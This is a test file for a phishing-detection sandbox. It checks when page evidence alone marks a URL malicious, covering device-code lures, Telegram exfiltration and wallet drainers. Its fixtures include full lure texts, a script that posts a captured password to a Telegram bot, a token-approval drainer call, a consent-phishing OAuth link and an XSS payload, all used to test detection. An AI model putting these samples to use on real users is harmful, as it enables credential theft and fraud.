/**
 * The conclusive tier: the only path by which page evidence alone makes a URL malicious. A full device-code lure
 * (A non-Microsoft host, B real-format code, C pretext/pressure next to the code) is malicious with every signal listed; dropping any one signal leaves the ordinary capped result; documentation, tutorials, blog posts,
 * training pages and assurance text never match; scattered words never combine; look-alike hosts count as
 * non-Microsoft; no ordinary rule can reach malicious; the record, Markdown, graph and both pages carry the result.
 */
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { createElement } from 'react';
import { renderToString } from 'react-dom/server';
import { analyzePage, combinedAssessment, PAGE_RULES } from '../shared/pageAnalysis';
import { conclusiveTechniques, DEVICE_USER_CODE } from '../shared/pageConclusive';
import { CONCLUSIVE_TECHNIQUES, conclusiveId, isConclusiveSignal, validCombination } from '../shared/conclusive';
import { CAPTURE_LIMITS, emptyPage, reduceLiveCapture, sanitizeCapture, type CaptureForm, type PageAction, type PageCapture, type PageContent, type SandboxCaptureResult } from '../shared/pageCapture';
import { captureMarkdown, parseCaptureRecord, toCaptureRecord } from '../shared/captureRecord';
import { normalizeCapture } from '../shared/graph/normalize/capture';
import { assessUrl, parseTargetUrl } from '../shared/url';
import { CaptureResults } from '../src/components/sandbox/CaptureResults';
import { CaptureView } from '../src/components/sandbox/CaptureView';
import type { UrlLookup, UrlSignal } from '../shared/types';
import { EXTRACT_SCRIPT } from '../worker/_lib/pageExtract';
import { bqlData, extract, inline, pageForm } from './fixtures/sandbox';

function cap(url: string, x: Partial<PageCapture> = {}, page: Partial<PageContent> = {}): PageCapture {
  const host = new URL(url).hostname;
  return {
    requestedUrl: url, finalUrl: url, finalHost: host, status: 200, documents: [{ url, status: 200 }], title: '', lang: 'en',
    meta: [], metaRefresh: null, canonical: null, headers: [], cookies: [], text: '', favicon: null, forms: [],
    page: { ...emptyPage(), ...page }, iframes: [], links: { total: 0, externalHosts: [] }, requests: [], hosts: [host], downloads: [], tls: null, truncated: [], ...x,
  };
}
const action = (text: string, target: string | null, kind: PageAction['kind'] = 'button'): PageAction => ({ kind, text, target, targetHost: target ? new URL(target).hostname : null, visible: true });
const noLookup = { signals: [] as UrlSignal[], checked: 0, attempted: 0 };
const run = (c: PageCapture) => analyzePage(c, []).signals;
const verdictOf = (c: PageCapture) => combinedAssessment(noLookup, run(c), c);
const conclusive = (s: UrlSignal[]) => s.find((x) => x.id === 'sandbox-conclusive-device-code');
const partial = (s: UrlSignal[]) => s.find((x) => x.id === 'sandbox-partial-device-code');
const ctxOf = (c: PageCapture) => ({ capture: c, scripts: [], requested: null, final: (() => { const r = parseTargetUrl(c.finalUrl ?? ''); return r.ok ? r.value : null; })(), serverFinalUrl: null });

const LURE_HOST = 'https://teams-meeting.evil.example/join';
const LURE_TEXT = [
  'Microsoft Teams',
  'You have been invited to a secure meeting.',
  'To join the meeting, enter this code at https://microsoft.com/devicelogin',
  'HXQ4M8BTP',
  'Copy code',
  'Code expires in 14:59',
].join('\n');
const lure = (url = LURE_HOST, text = LURE_TEXT, page: Partial<PageContent> = { actions: [action('Copy code', null)] }) => cap(url, { title: 'Microsoft Teams meeting', text }, page);

describe('conclusive tier: full device-code lure', () => {
  it('A to C on a non-Microsoft host returns malicious, with all three signals and their evidence', () => {
    const c = lure();
    const s = run(c);
    const f = conclusive(s)!;
    assert.ok(f, 'conclusive finding present');
    assert.equal(f.title, 'Conclusive: Device code phishing');
    assert.ok(isConclusiveSignal(f));
    assert.deepEqual(f.combination!.signals.map((x) => [x.key, x.matched]), [['A', true], ['B', true], ['C', true]]);
    const ev = Object.fromEntries(f.combination!.signals.map((x) => [x.key, x.evidence ?? '']));
    assert.match(ev.A, /teams-meeting\.evil\.example is not operated by Microsoft/);
    assert.match(ev.B, /HXQ4M8BTP/);
    assert.match(ev.C, /copy button/);
    assert.match(ev.C, /live countdown/);
    assert.match(ev.C, /access gating/);
    const a = verdictOf(c);
    assert.equal(a.verdict, 'malicious');
    assert.ok(a.score >= 80);
    assert.match(a.summary, /page evidence alone/);
    assert.match(a.summary, /not from a threat feed/);
    // The ordinary device-code finding is still there, unchanged.
    assert.equal(s.find((x) => x.id === 'sandbox-device-code')?.severity, 'high');
  });

  it('conclusiveTechniques returns the technique id, the matching signals and evidence per signal', () => {
    const r = conclusiveTechniques(ctxOf(lure()));
    assert.equal(r.length, 1);
    assert.equal(r[0].technique, 'device-code');
    assert.deepEqual(r[0].signals.map((x) => x.key), ['A', 'B', 'C']);
    assert.ok(r[0].signals.every((x) => x.evidence.length > 0 && x.evidence.length <= 300));
  });

  it('no device-login reference is needed: a code with access-gating wording on a non-Microsoft host is enough', () => {
    const c = lure('https://docs-share.evil.example/v', 'Secure document\nEnter this code to view the document\nK7PQ2RX9M', { actions: [] });
    const f = conclusive(run(c))!;
    assert.ok(f);
    assert.match(f.combination!.signals[2].evidence!, /access gating/);
    assert.equal(verdictOf(c).verdict, 'malicious');
  });

  it('a script that auto-opens the sign-in page counts as D', () => {
    const text = 'Go to https://microsoft.com/devicelogin and enter the code\nHXQ4M8BTP';
    const c = cap('https://x.evil.example/', { text });
    const s = analyzePage(c, [{ inline: true, src: null, host: null, text: 'setTimeout(()=>window.open("https://microsoft.com/devicelogin"),500)' }]).signals;
    assert.ok(conclusive(s));
  });
});

describe('conclusive tier: partial matches stay capped and name the missing signal', () => {
  const variants: [string, PageCapture][] = [
    ['A', lure('https://contoso.sharepoint.com/sites/x/meet.aspx')],
    ['B', lure(LURE_HOST, LURE_TEXT.replace('HXQ4M8BTP', 'XXXXXXXXX'))],
    ['C', lure(LURE_HOST, 'Go to https://microsoft.com/devicelogin and enter the code\nHXQ4M8BTP', { actions: [] })],
  ];
  for (const [missing, c] of variants) {
    it(`without ${missing}: never malicious, local cap holds, and the partial note names ${missing}`, () => {
      const s = run(c);
      assert.equal(conclusive(s), undefined);
      const p = partial(s)!;
      assert.ok(p, 'partial note present');
      assert.equal(p.severity, 'info');
      assert.deepEqual(p.combination!.missing, [missing]);
      assert.match(p.title, new RegExp(`Not conclusive: Device code phishing \\(missing ${missing}\\)`));
      const a = verdictOf(c);
      assert.notEqual(a.verdict, 'malicious');
      assert.ok(a.score <= 60, `score ${a.score}`);
    });
  }
});

describe('conclusive tier: false-positive safeguards', () => {
  it("Microsoft's own device-login page keeps its info note and never matches", () => {
    for (const u of ['https://microsoft.com/devicelogin', 'https://login.microsoftonline.com/common/oauth2/deviceauth']) {
      const s = run(cap(u, { text: 'Enter code\nEnter the code displayed on your app or device.\nNext' }));
      assert.equal(s.find((x) => x.id === 'sandbox-device-code-entry')?.severity, 'info');
      assert.equal(conclusive(s), undefined);
      assert.equal(partial(s), undefined);
    }
  });

  it('the full lure wording on a Microsoft-operated host never matches (A fails)', () => {
    for (const u of ['https://learn.microsoft.com/en-us/x', 'https://login.microsoftonline.com/common/x', 'https://contoso.sharepoint.com/s']) {
      assert.equal(conclusive(run(lure(u))), undefined, u);
      assert.notEqual(verdictOf(lure(u)).verdict, 'malicious', u);
    }
  });

  it('a tutorial with the CLI output in a code block (and a Copy button) does not match', () => {
    const out = 'To sign in, use a web browser to open the page https://microsoft.com/devicelogin and enter the code FH6RVJ5UP to authenticate.';
    const c = cap('https://blog.devtools.example/azure-cli-login', { text: `Signing in with the device code flow\nRun az login --use-device-code. The CLI prints:\n${out}\nCopy\nThe code expires in 15 minutes.` }, { actions: [action('Copy', null)], quoted: [out], quotedCodes: ['FH6RVJ5UP'] });
    const s = run(c);
    assert.equal(conclusive(s), undefined);
    assert.notEqual(verdictOf(c).verdict, 'malicious');
  });

  it('a tutorial with an inline example code, a static expiry and a far-away Copy button does not match', () => {
    const filler = 'Lorem ipsum dolor sit amet. '.repeat(40);
    const c = cap('https://tutorials.example/device-flow', { text: `Device code flow explained\nOpen https://microsoft.com/devicelogin and enter the code FH6RVJ5UP to authenticate. The code expires in 15 minutes.\n${filler}\nCopy link` }, { actions: [action('Copy', null)] });
    assert.equal(conclusive(run(c)), undefined);
    assert.notEqual(verdictOf(c).verdict, 'malicious');
  });

  it('a blog post quoting the lure (quotation marks) does not match', () => {
    const c = cap('https://research.example/device-code-phishing', { text: 'Device code phishing is back\nThe lure read: “To view the document, enter this code at microsoft.com/devicelogin: QW3RT7YUP. The code expires in 09:59.”\nDefenders should block the device code flow.' });
    assert.equal(conclusive(run(c)), undefined);
    assert.notEqual(verdictOf(c).verdict, 'malicious');
  });

  it('a security-awareness page quoting the lure in a blockquote does not match', () => {
    const quoted = 'Enter this code to view the document Z8KD2M4QP Go to aka.ms/devicelogin Code expires in 04:59';
    const c = cap('https://awareness.training.example/spot-the-phish', { text: `Spot the phish\nEnter this code to view the document\nZ8KD2M4QP\nGo to aka.ms/devicelogin\nCode expires in 04:59\nReport messages like this to the security team.` }, { quoted: [quoted], quotedCodes: ['Z8KD2M4QP'], actions: [action('Copy', null)] });
    assert.equal(conclusive(run(c)), undefined);
    assert.notEqual(verdictOf(c).verdict, 'malicious');
  });

  it('a page with only a countdown and a copy button does not match and is not reported', () => {
    const c = cap('https://shop.example/checkout', { text: 'Your basket is reserved\nTime left 04:59\nDiscount code\nCopy' }, { actions: [action('Copy', null)] });
    const s = run(c);
    assert.equal(conclusive(s), undefined);
    assert.equal(partial(s), undefined);
    assert.notEqual(verdictOf(c).verdict, 'malicious');
  });

  it('a page whose assurance text claims it is verified is not called malicious', () => {
    const c = cap('https://portal.example/', { text: 'This page is verified by Microsoft. Device login verified ✓ Safe and secure. Norton Secured.' });
    assert.equal(conclusive(run(c)), undefined);
    assert.notEqual(verdictOf(c).verdict, 'malicious');
  });

  it('the code pattern: nine upper-case letters and digits with both, standing alone', () => {
    const codes = (t: string) => [...t.matchAll(DEVICE_USER_CODE)].map((m) => m[0]).filter((x) => /[A-Z]/.test(x) && /\d/.test(x));
    assert.deepEqual(codes('code HXQ4M8BTP now'), ['HXQ4M8BTP']);
    assert.deepEqual(codes('IMPORTANT XXXXXXXXX 123456789'), []);
    assert.deepEqual(codes('AB12CD34 AB12CD34EF hxq4m8btp'), [], 'eight, ten, lower-case');
    assert.deepEqual(codes('https://x.example/HXQ4M8BTP ?c=HXQ4M8BTP HXQ4M8BTP-2 x.HXQ4M8BTP'), [], 'inside URLs, parameters and words');
  });
});

describe('conclusive tier: hostile input', () => {
  it('matching words scattered through a large text never combine', () => {
    const pad = (n: number) => 'Company news and updates for our valued customers. '.repeat(n);
    const text = [pad(5), 'Reference HXQ4M8BTP', pad(200), 'Visit https://microsoft.com/devicelogin to enter it', pad(200), 'Copy code', 'Offer expires in 14:59', pad(150), 'Enter this code to view the document.'].join('\n').slice(0, 32_000);
    const c = cap('https://news.example/', { text }, { actions: [action('Copy code', null)] });
    const s = run(c);
    assert.equal(conclusive(s), undefined);
    assert.notEqual(verdictOf(c).verdict, 'malicious');
  });

  it('look-alike hosts are non-Microsoft (A matches), so the lure on them is conclusive', () => {
    const lookalike = new URL('https://mіcrosoft.com/devicelogin').hostname; // Cyrillic і: the parser gives punycode
    assert.match(lookalike, /^xn--/);
    for (const u of ['https://microsoft.com.evil.example/devicelogin', `https://${lookalike}/devicelogin`, 'https://login-microsoftonline.com.evil.example/x', 'https://evilmicrosoft.com/']) {
      const s = run(lure(u));
      assert.ok(conclusive(s), u);
      assert.equal(verdictOf(lure(u)).verdict, 'malicious', u);
    }
  });

  it('page text claiming a Microsoft host satisfies nothing: A comes from the browser-reported host only', () => {
    const c = lure('https://contoso.sharepoint.com/x', `${LURE_TEXT}\nThis page is hosted on teams-meeting.evil.example`);
    assert.equal(conclusive(run(c)), undefined);
    const d = lure(LURE_HOST, `${LURE_TEXT}\nOfficial page of login.microsoftonline.com`);
    assert.match(conclusive(run(d))!.combination!.signals[0].evidence!, /teams-meeting\.evil\.example/);
  });

  it('assurance text never lowers the score or removes the conclusive result', () => {
    const plain = lure();
    const reassured = lure(LURE_HOST, `${LURE_TEXT}\nVerified by Microsoft ✓ This page is safe. Protected by Norton Secured and McAfee SECURE.`);
    assert.ok(conclusive(run(reassured)));
    assert.equal(verdictOf(reassured).verdict, 'malicious');
    assert.ok(verdictOf(reassured).score >= verdictOf(plain).score);
    const weak = cap('https://x.evil.example/', { text: 'Go to https://microsoft.com/devicelogin' });
    const weakSafe = cap('https://x.evil.example/', { text: 'Go to https://microsoft.com/devicelogin\nThis page is verified safe by Microsoft.' });
    assert.ok(verdictOf(weakSafe).score >= verdictOf(weak).score);
  });
});

describe('conclusive tier: regression', () => {
  const CLI = '04b07795-8ddb-461a-bbee-02f9e1bf7b46';
  const AUTHZ = 'https://login.microsoftonline.com/common/oauth2/v2.0/authorize';
  const pwForm: CaptureForm = {
    actionUrl: 'https://collect.other.example/post', actionHost: 'collect.other.example', actionPath: '/post', method: 'post', crossSite: true, scriptedAction: false,
    inputs: [{ tag: 'input', type: 'email', name: 'loginfmt', autocomplete: null }, { tag: 'input', type: 'password', name: 'passwd', autocomplete: null }],
    hiddenNames: ['flowToken'], hasPassword: true, hasCard: false, hasOtp: false, hasEmail: true, real: true,
  };
  const kitchenSink = cap('https://paypal-secure.login-verify.example/', {
    title: 'PayPal: Sign in to your account', forms: [pwForm], hosts: ['paypal-secure.login-verify.example', 'aadcdn.msauth.net'],
    text: 'Your account has been suspended. Verify your identity within 24 hours.\nYour computer is infected with a virus detected alert. Call Microsoft support +1 800 555 0100 now. Do not close this window.\nPress Win+R, press Ctrl+V and press Enter to verify you are human.\nCopy the entire URL from the address bar and paste it below.\nGo to https://microsoft.com/devicelogin',
  }, {
    kit: ['i0116', 'idSIButton9', 'passwd'],
    actions: [action('Sign in', `${AUTHZ}?client_id=${CLI}&response_type=code&scope=openid&redirect_uri=http%3A%2F%2Flocalhost%3A8400`), action('Review document', `${AUTHZ}?client_id=11111111-2222-3333-4444-555555555555&scope=Mail.Read%20Mail.Send%20Files.ReadWrite.All%20offline_access&redirect_uri=https%3A%2F%2Fcb.evil.example`)],
    identity: { urls: [], clientIds: [], clipboardWrite: true, opensIdentityWindow: false, navigatesToIdentity: false, kitStrings: [] },
  });

  it('every ordinary rule firing at once stays suspicious with at most 60 points, and no rule output carries a combination', () => {
    const all = run(kitchenSink);
    // the kitchen sink is also a credential-harvesting page (PayPal title, password form posting elsewhere): that is the
    // conclusive tier, so it is set aside here; every ORDINARY finding together stays capped
    assert.deepEqual(all.filter(isConclusiveSignal).map((x) => x.id), ['sandbox-conclusive-credential-harvest']);
    const s = all.filter((x) => !x.combination);
    assert.ok(s.filter((x) => x.severity === 'high').length >= 5, 'many high findings');
    const a = assessUrl(s, 0, 0);
    assert.equal(a.verdict, 'suspicious');
    assert.ok(a.score <= 60, `score ${a.score}`);
    for (const rule of PAGE_RULES) {
      const out = rule.run(ctxOf(kitchenSink) as never);
      assert.ok(out.every((x) => !x.combination), rule.id);
    }
  });

  it('local findings of any severity, any number, or marked confirmed never make malicious on their own', () => {
    const many: UrlSignal[] = Array.from({ length: 8 }, (_, i) => ({ id: `sandbox-x${i}`, severity: 'critical', source: 'sandbox', title: 't', group: undefined }));
    const a = assessUrl([...many, { id: 'heur', severity: 'critical', source: 'heuristic', title: 'h', confirmed: true }, { id: 'sandbox-c', severity: 'high', source: 'sandbox', title: 'c', confirmed: true }], 0, 0);
    assert.equal(a.verdict, 'suspicious');
    assert.ok(a.score <= 60);
  });

  it('a forged or incomplete combination is not conclusive: wrong id, wrong source, unknown technique, missing evidence', () => {
    const good = conclusive(run(lure()))!;
    const forged: UrlSignal[] = [
      { ...good, id: 'sandbox-device-code' },
      { ...good, source: 'heuristic' },
      { ...good, combination: { ...good.combination!, technique: 'consentfix' } },
      { ...good, combination: { ...good.combination!, signals: good.combination!.signals.map((x) => (x.key === 'C' ? { ...x, evidence: null } : x)) } },
      { ...good, combination: { ...good.combination!, signals: good.combination!.signals.slice(0, 2), conclusive: true } },
    ];
    for (const f of forged) {
      assert.equal(isConclusiveSignal(f), false);
      assert.notEqual(assessUrl([f], 0, 0).verdict, 'malicious');
    }
    assert.equal(validCombination({ technique: 'device-code', conclusive: true, signals: [] })?.conclusive, false);
  });

  it('the conclusive list is tiny and hard-coded: device code, credential harvesting, Telegram exfiltration, wallet drainer', () => {
    assert.deepEqual(Object.keys(CONCLUSIVE_TECHNIQUES), ['device-code', 'credential-harvest', 'telegram-exfil', 'wallet-drainer']);
    assert.equal(conclusiveId('device-code'), 'sandbox-conclusive-device-code');
  });

  it('external malicious evidence still wins, and mentions the page result', () => {
    const vt: UrlSignal = { id: 'urlhaus-online', severity: 'critical', source: 'urlhaus', title: 'listed', confirmed: true };
    const a = combinedAssessment({ signals: [vt], checked: 1, attempted: 1 }, run(lure()), lure());
    assert.equal(a.verdict, 'malicious');
    assert.match(a.summary, /Flagged as malicious by 1 source/);
    assert.match(a.summary, /conclusive on its own/);
  });
});

describe('conclusive tier: record, Markdown and investigation graph', () => {
  const result = (c: PageCapture): SandboxCaptureResult => ({
    status: 'captured', reason: null, url: c.requestedUrl, capturedAt: '2026-11-23T10:00:00.000Z', capture: c, signals: run(c), screenshot: null,
    providers: [{ name: 'Browserless capture', ok: true, ms: 1 }], trace: null, closed: true, quota: null, rawHtml: null,
  });

  it('the saved record keeps the combination (re-validated) and no page text beyond the capped excerpts', () => {
    const c = lure(LURE_HOST, `${LURE_TEXT}\n${'Company news and updates. '.repeat(60)}\nUnrelated marker paragraph that must not be stored.`);
    const rec = toCaptureRecord(result(c), 'c-test-0001', '2026-11-23T10:00:00.000Z')!;
    const f = rec.findings.find((x) => x.id === 'sandbox-conclusive-device-code')!;
    assert.equal(f.combination?.conclusive, true);
    assert.deepEqual(f.combination!.signals.map((x) => x.key), ['A', 'B', 'C']);
    assert.ok(!JSON.stringify(rec).includes('Unrelated marker paragraph'));
    // A tampered stored record cannot claim conclusive without the evidence.
    const tampered = JSON.parse(JSON.stringify(rec));
    tampered.findings.find((x: { id: string }) => x.id === 'sandbox-conclusive-device-code').combination.signals[1].evidence = '';
    const back = parseCaptureRecord(tampered)!;
    assert.equal(back.findings.find((x) => x.id === 'sandbox-conclusive-device-code')!.combination!.conclusive, false);
    assert.equal(back.findings.find((x) => x.id === 'sandbox-device-code')!.combination, null);
  });

  it('the Markdown summary states the page-evidence verdict and lists every signal, defanged', () => {
    const md = captureMarkdown(toCaptureRecord(result(lure()), 'c-test-0002', '2026-11-23T10:00:00.000Z')!);
    assert.match(md, /## Verdict from page evidence/);
    assert.match(md, /Conclusive: Device code phishing/);
    assert.match(md, /not from a threat feed/);
    for (const k of ['A ✓', 'B ✓', 'C ✓']) assert.ok(md.includes(k), k);
    assert.ok(!md.includes('D ✓'));
    assert.ok(!md.includes('https://microsoft.com/devicelogin'), 'defanged');
  });

  it('the investigation graph has a conclusive step with the signals and tags the URL', () => {
    const d = normalizeCapture(result(lure()), { collectedAt: '2026-11-23T10:00:00.000Z' });
    const step = d.steps.find((s) => s.label === 'Conclusive page evidence: Device code phishing')!;
    assert.ok(step);
    assert.match(step.result ?? '', /malicious from page evidence alone/);
    assert.match(step.detail ?? '', /A ✓.*B ✓.*C ✓/);
    assert.ok(d.entities[0].tags.includes('sandbox:conclusive-device-code'));
    const p = normalizeCapture(result(lure(LURE_HOST, LURE_TEXT.replace('HXQ4M8BTP', 'XXXXXXXXX'))), { collectedAt: '2026-11-23T10:00:00.000Z' });
    assert.match(p.steps.find((s) => s.label === 'Not conclusive: Device code phishing')?.result ?? '', /missing B/);
  });
});

describe('conclusive tier: both pages render it as escaped plain text', () => {
  const evil = lure(LURE_HOST, LURE_TEXT.replace('Microsoft Teams', 'Microsoft Teams <b>x</b> <a href="https://evil.example/">go</a>').replace('HXQ4M8BTP', 'HXQ4M8BTP <img src=x onerror=alert(1)>'));
  const res: SandboxCaptureResult = {
    status: 'captured', reason: null, url: LURE_HOST, capturedAt: '2026-11-23T10:00:00.000Z', capture: evil, signals: run(evil), screenshot: null,
    providers: [{ name: 'Browserless capture', ok: true, ms: 1 }], trace: null, closed: true, quota: null, rawHtml: null,
  };
  const lookup = { url: LURE_HOST, lookupUrl: LURE_HOST, verdict: 'unknown', score: 8, signals: [], checked: 0, attempted: 2, providers: [], trace: null } as unknown as UrlLookup;

  for (const [page, props] of [['URL Intelligence', { lookup }], ['URL Sandbox', { lookup: null }]] as const) {
    it(`${page}: "Conclusive" label, every signal, page-evidence statement, nothing linked`, () => {
      const html = renderToString(createElement(CaptureView, { result: res, saveFlags: null, actions: false, ...props } as never)).replace(/<!-- -->/g, '');
      assert.match(html, /Conclusive: Device code phishing/);
      assert.match(html, />Malicious</);
      assert.match(html, /not from a threat feed/);
      for (const k of ['A ✓', 'B ✓', 'C ✓']) assert.ok(html.includes(k), k);
      assert.ok(html.includes('microsoft[.]com/devicelogin'), 'defanged evidence');
      assert.ok(!/<a\s/i.test(html), 'no links at all');
      assert.ok(!html.includes('<img src=x'), 'captured markup escaped');
      assert.ok(!html.includes('<b>x</b>'), 'captured markup escaped');
    });
  }

  it('each finding is shown once: the technique block has it in full and the page-findings list leaves it out', () => {
    const html = renderToString(createElement(CaptureResults, { result: res })).replace(/<!-- -->/g, '');
    const count = (t: string) => html.split(t).length - 1;
    assert.equal(count('Conclusive: Device code phishing'), 1, 'the conclusive combination once');
    const dc = res.signals.find((x) => x.id === 'sandbox-device-code')!;
    assert.ok(dc);
    const esc = (t: string) => renderToString(createElement('i', null, t)).slice(3, -4);
    assert.equal(count(esc(dc.title)), 1, 'the device-code finding once');
    if (dc.detail) assert.equal(count(esc(dc.detail)), 1, 'its description is kept, once');
    assert.equal(count('Every independent signal this technique needs'), 0, 'the conclusive finding is not repeated as a list item');
    assert.match(html, /Sandbox capture · high confidence/, 'the confidence line is kept in the block');
  });

  it('a partial match renders "Not conclusive" with the missing signal', () => {
    const c = lure(LURE_HOST, LURE_TEXT.replace('HXQ4M8BTP', 'XXXXXXXXX'));
    const html = renderToString(createElement(CaptureResults, { result: { ...res, capture: c, signals: run(c) } })).replace(/<!-- -->/g, '');
    assert.match(html, /Not conclusive: Device code phishing \(missing B\)/);
    assert.match(html, /B ✗ missing/);
    assert.ok(!html.includes('Conclusive: Device code phishing<'));
  });
});

describe('conclusive tier: the quoted-text extraction fields', () => {
  it('are capped and filtered in the sanitiser, and dropped by the end-of-session reduction', async () => {
    const raw = JSON.parse(extract({ text: 'x' }));
    raw.page = { quoted: Array.from({ length: 100 }, (_, i) => `Q${i} ${'y'.repeat(900)}`), quotedCodes: ['HXQ4M8BTP', 'lower1234', '"><script>', 'HXQ4M8BTP', 42, ...Array.from({ length: 200 }, (_, i) => `ABCD${String(10000 + i)}`)] };
    const { capture: c } = await sanitizeCapture('https://phish.example.net/login', bqlData({ extract: JSON.stringify(raw) }).data);
    assert.equal(c.page.quoted.length, CAPTURE_LIMITS.quoted);
    assert.ok(c.page.quoted.every((q) => q.length <= CAPTURE_LIMITS.quotedChars));
    assert.ok(c.page.quotedCodes.length <= CAPTURE_LIMITS.quotedCodes);
    assert.ok(c.page.quotedCodes.every((t) => /^[A-Z0-9]{9}$/.test(t)));
    assert.equal(c.page.quotedCodes.filter((t) => t === 'HXQ4M8BTP').length, 1);
    assert.ok(c.truncated.some((t) => t.startsWith('quoted or code text')));
    const r = reduceLiveCapture(c);
    assert.deepEqual([r.page.quoted, r.page.quotedCodes], [[], []]);
  });

  it('the extraction script collects them only from visible code, pre and quotation elements', () => {
    assert.match(EXTRACT_SCRIPT, /pre,code,blockquote,q,kbd,samp,tt/);
    assert.match(EXTRACT_SCRIPT, /out\.page\.quotedCodes/);
  });
});

/* ---------------------------------------------------------------- Telegram exfiltration and wallet drainer */

const TG = '1234567890:AAEexampleexampleexampleexampleexam';
const TG_SECRET = TG.split(':')[1];
const conclusiveOfPage = (c: PageCapture, scripts: Parameters<typeof analyzePage>[1] = []) => analyzePage(c, scripts).signals;

describe('conclusive tier: credential exfiltration to a Telegram bot', () => {
  const kit = inline(`document.querySelector('form').onsubmit = e => { e.preventDefault(); const p = document.querySelector('#pass').value; fetch('https://api.telegram.org/bot${TG}/sendMessage?chat_id=1&text=' + p); };`);

  it('a password field whose script reads it and names a bot with its token is conclusive, with the token removed', () => {
    const c = cap('https://secure-docs.example.net/login', { forms: [pageForm({ actionUrl: 'https://secure-docs.example.net/login', actionHost: 'secure-docs.example.net' })] });
    const s = conclusiveOfPage(c, [kit]);
    const hit = s.find((x) => x.id === conclusiveId('telegram-exfil'));
    assert.ok(hit, s.map((x) => x.id).join());
    assert.equal(hit!.severity, 'critical');
    assert.ok(isConclusiveSignal(hit!));
    assert.equal(assessUrl(s, 0, 0).verdict, 'malicious');
    assert.ok(!JSON.stringify(s).includes(TG_SECRET), 'the bot token never reaches a finding');
  });

  it('an orphan password field and a bot built by concatenation in an unrelated script is conclusive too', () => {
    const c = cap('https://x.example.net/', { forms: [pageForm({ real: false, actionUrl: null, actionHost: null })] });
    const s = conclusiveOfPage(c, [inline(`const t = '${TG}'; fetch('https://api.telegram.org/bot' + t + '/sendMessage', { method: 'POST', body: data });`)]);
    assert.ok(s.some((x) => x.id === conclusiveId('telegram-exfil')));
  });

  it('a password form posting to its own site on a page with a support-bot script is only partial', () => {
    const c = cap('https://shop.example.net/login', { forms: [pageForm({ actionUrl: 'https://shop.example.net/login', actionHost: 'shop.example.net' })] });
    const s = conclusiveOfPage(c, [inline(`fetch('https://api.telegram.org/bot${TG}/sendMessage', { method: 'POST', body: JSON.stringify({ text: 'new visitor' }) })`)]);
    assert.ok(!s.some((x) => x.id === conclusiveId('telegram-exfil')));
    const partial = s.find((x) => x.id === 'sandbox-partial-telegram-exfil');
    assert.deepEqual(partial?.combination?.missing, ['C']);
    assert.notEqual(assessUrl(s, 0, 0).verdict, 'malicious');
  });

  it('a Telegram bot tutorial (no credential field) reports nothing in the tier', () => {
    const s = conclusiveOfPage(cap('https://docs.example.org/telegram-bots', { text: 'Call https://api.telegram.org/bot<token>/getMe' }), [inline(`// curl https://api.telegram.org/bot${TG}/getMe`)]);
    assert.ok(!s.some((x) => /telegram-exfil/.test(x.id)));
  });

  it('a forged combination without the token signal is rejected', () => {
    const forged = { technique: 'telegram-exfil', conclusive: true, signals: [{ key: 'A', matched: true, evidence: 'password field' }, { key: 'C', matched: true, evidence: 'orphan' }] };
    assert.equal(validCombination(forged)?.conclusive, false);
    const sig: UrlSignal = { id: conclusiveId('telegram-exfil'), severity: 'critical', source: 'sandbox', title: 'x', combination: forged as never };
    assert.equal(isConclusiveSignal(sig), false);
  });
});

describe('conclusive tier: crypto wallet drainer', () => {
  const drainer = inline(`await ethereum.request({ method: 'eth_requestAccounts' }); await token.approve(spender, ethers.MaxUint256);`);
  const lure = (x: Partial<PageCapture> = {}, page: Partial<PageContent> = {}) => cap('https://uniswap-airdrop.example.net/', { title: 'Uniswap | Claim', text: 'Connect your wallet to claim your rewards before the snapshot.', ...x }, page);

  it('approval + connect + an unquoted claim lure + a crypto brand on a foreign host is conclusive', () => {
    const s = conclusiveOfPage(lure(), [drainer]);
    const hit = s.find((x) => x.id === conclusiveId('wallet-drainer'));
    assert.ok(hit, s.map((x) => x.id).join());
    assert.equal(assessUrl(s, 0, 0).verdict, 'malicious');
    assert.equal(hit!.combination!.signals.length, 4);
  });

  it('the real dApp on its own domain reports nothing in the tier', () => {
    const s = conclusiveOfPage(cap('https://app.uniswap.org/swap', { title: 'Uniswap Interface', text: 'Swap anytime, anywhere.' }), [drainer]);
    assert.ok(!s.some((x) => /wallet-drainer/.test(x.id) && x.combination));
  });

  it('a security blog quoting the lure stays partial (C excluded), not malicious', () => {
    const quoted = 'Connect your wallet to claim your rewards';
    const s = conclusiveOfPage(lure({ text: `Researchers saw pages saying “${quoted}” before draining wallets.` }, { quoted: [quoted] }), [drainer]);
    assert.ok(!s.some((x) => x.id === conclusiveId('wallet-drainer')));
    assert.deepEqual(s.find((x) => x.id === 'sandbox-partial-wallet-drainer')?.combination?.missing, ['C']);
  });

  it('a forged four-signal record with an empty evidence line is rejected', () => {
    const forged = { technique: 'wallet-drainer', signals: ['A', 'B', 'C', 'D'].map((key) => ({ key, matched: true, evidence: key === 'D' ? '' : 'x' })) };
    assert.equal(validCombination(forged)?.conclusive, false);
  });
});
